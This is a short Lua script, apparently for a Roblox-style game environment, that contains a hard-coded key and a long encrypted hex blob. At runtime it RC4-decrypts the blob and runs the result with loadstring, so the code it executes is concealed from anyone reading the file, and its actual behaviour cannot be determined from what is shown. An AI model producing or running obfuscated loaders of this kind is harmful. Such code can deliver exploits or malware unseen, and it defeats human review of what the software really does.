--[[ ⚓ El Capitan on top ]]
local k="ded9084a9f018abc41a910842cd6972d1dd2fc799f01097d84e801fefc92b026"
local d="2eef9fcadff954129e37556fbf708d7251af4e828d8040674547b5f0f9feda9710ee233d0cd921a5128ae5bda8e93f5568f824536e1a9ae2f93eb0d2fc5741c37e6829b24f1abc65baedd910c1df080a813ba815dd934946860c56322adf03c432718796a3c426759323ee3d80bbec39e1245202c52bb44e6b97b58490e49f7b72e8333840134d0fd67f87f4380cccaa58f5f503fbc02af7f430271cdb3bfe4949452dc2072c502c3100589577583bc9eeb404267da582c0ddd23667e46b22b47b8db257b84ea0affc926bf39fafc70ebf354ea7ee1048f4f2c0692102cf03f210ce4df52de9aeb49817eb196717e79ffa92f69d101ce0d3e2e1f7a435c924fc5589d07bd81e9963cc7b1bd55496c4f2d7c39f78139f0eca94218187f0b670709c66bcddec711b42fb28898f7fb3"
local function hx(s)
  local r={}
  for i=1,#s,2 do r[#r+1]=tonumber(s:sub(i,i+1),16) end
  return r
end
local function rc4(key,data)
  local S={}
  for i=0,255 do S[i]=i end
  local j=0
  for i=0,255 do
    j=(j+S[i]+key[i%#key+1])%256
    S[i],S[j]=S[j],S[i]
  end
  local out={}
  local i,j=0,0
  for n=1,#data do
    i=(i+1)%256
    j=(j+S[i])%256
    S[i],S[j]=S[j],S[i]
    local t=(S[i]+S[j])%256
    out[n]=string.char(bit32.bxor(data[n],S[t]))
  end
  return table.concat(out)
end
local kb=hx(k)
local db=hx(d)
local src=rc4(kb,db)
local fn,err=loadstring(src)
if not fn then error(err) end
fn()
